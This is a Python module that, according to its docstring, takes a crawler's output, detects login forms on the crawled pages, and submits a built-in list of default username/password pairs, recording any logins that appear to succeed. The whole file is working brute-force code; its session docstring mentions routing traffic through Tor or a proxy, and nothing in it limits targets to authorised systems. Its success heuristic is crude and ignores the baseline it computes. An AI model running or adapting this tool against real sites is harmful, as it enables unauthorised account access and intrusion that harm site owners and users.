"""
Login bruteforce module — auto-detects login forms and tries credential pairs.

Detection: looks for a <form> containing a password-type input.
Identifies the username field by checking input names against common patterns
(email, user, username, login, etc.).
"""

import re
import requests
from urllib.parse import urljoin

# Patterns to identify the username/email field
_USER_FIELD_RE = re.compile(r"^(email|user|username|login|usr|uid|account)$", re.IGNORECASE)
_PASS_FIELD_RE = re.compile(r"^(password|pass|passwd|pwd)$", re.IGNORECASE)

# Full form parser — captures method, action, and all inputs with type
_FORM_RE   = re.compile(r"<form([^>]*)>(.*?)</form>", re.IGNORECASE | re.DOTALL)
_ATTR_RE   = re.compile(r'(\w+)=["\']([^"\']*)["\']', re.IGNORECASE)
_INPUT_RE  = re.compile(r"<input([^>]*)>", re.IGNORECASE)

DEFAULT_CREDENTIALS = [
    ("admin",    "admin"),
    ("admin",    "password"),
    ("admin",    "123456"),
    ("admin",    "admin123"),
    ("root",     "root"),
    ("root",     "toor"),
    ("test",     "test"),
    ("user",     "user"),
    ("guest",    "guest"),
]


def _parse_forms(html: str, page_url: str) -> list[dict]:
    """Extract login-capable forms from raw HTML."""
    login_forms = []
    for form_match in _FORM_RE.finditer(html):
        attrs_str, body = form_match.group(1), form_match.group(2)
        attrs = dict(_ATTR_RE.findall(attrs_str))

        inputs = {}
        user_field = pass_field = None

        for inp in _INPUT_RE.finditer(body):
            inp_attrs = dict(_ATTR_RE.findall(inp.group(1)))
            name  = inp_attrs.get("name", "")
            itype = inp_attrs.get("type", "text").lower()
            value = inp_attrs.get("value", "")

            if itype == "password" or _PASS_FIELD_RE.match(name):
                pass_field = name
            elif _USER_FIELD_RE.match(name) or itype in ("email", "text"):
                if user_field is None:  # take the first match
                    user_field = name

            if name:
                inputs[name] = value  # carry hidden/csrf fields as-is

        if pass_field:
            action = attrs.get("action", "")
            login_forms.append({
                "action":     urljoin(page_url, action) if action else page_url,
                "method":     attrs.get("method", "POST").upper(),
                "user_field": user_field,
                "pass_field": pass_field,
                "extra":      inputs,
            })

    return login_forms


def _is_success(before_len: int, r: requests.Response) -> bool:
    """Heuristic: redirect or significant body change = likely success."""
    if r.history:  # followed a redirect
        return True
    body = r.text.lower()
    fail_signals = ("invalid", "incorrect", "wrong", "failed", "error",
                    "bad credentials", "unauthorized", "try again")
    return not any(sig in body for sig in fail_signals)


def run(crawl_data: dict, session: requests.Session, credentials: list[tuple] | None = None) -> dict:
    """
    Args:
        crawl_data: output of crawler.crawl()
        session:    transport session (Tor / direct / proxy)
        credentials: list of (username, password) tuples; defaults to built-in list

    Returns:
        {
          "login_forms": [...],
          "attempts": int,
          "hits": [{"url", "user_field", "pass_field", "username", "password"}],
          "error": str | None
        }
    """
    creds = credentials or DEFAULT_CREDENTIALS
    result = {"login_forms": [], "attempts": 0, "hits": [], "error": None}

    # Re-fetch each crawled page to parse its full HTML (crawler only stores URLs)
    login_forms = []
    for page_url in crawl_data.get("pages", []):
        try:
            r = session.get(page_url, timeout=8)
            forms = _parse_forms(r.text, page_url)
            login_forms.extend(forms)
        except requests.RequestException:
            continue

    if not login_forms:
        result["error"] = "No login forms detected"
        return result

    # Deduplicate by action URL
    seen = set()
    unique_forms = []
    for f in login_forms:
        if f["action"] not in seen:
            seen.add(f["action"])
            unique_forms.append(f)

    result["login_forms"] = [
        {"url": f["action"], "user_field": f["user_field"], "pass_field": f["pass_field"]}
        for f in unique_forms
    ]

    for form in unique_forms:
        action     = form["action"]
        method     = form["method"]
        user_field = form["user_field"]
        pass_field = form["pass_field"]

        if not user_field:
            continue  # can't bruteforce without knowing the username field

        # Baseline response length (empty creds) for comparison
        try:
            baseline = session.request(
                method, action,
                data={**form["extra"], user_field: "", pass_field: ""},
                timeout=8, allow_redirects=True,
            )
            baseline_len = len(baseline.text)
        except requests.RequestException:
            baseline_len = 0

        for username, password in creds:
            result["attempts"] += 1
            data = {**form["extra"], user_field: username, pass_field: password}
            try:
                r = session.request(method, action, data=data,
                                    timeout=8, allow_redirects=True)
                if _is_success(baseline_len, r):
                    result["hits"].append({
                        "url":        action,
                        "user_field": user_field,
                        "pass_field": pass_field,
                        "username":   username,
                        "password":   password,
                    })
                    break  # stop after first hit per form
            except requests.RequestException:
                continue

    return result
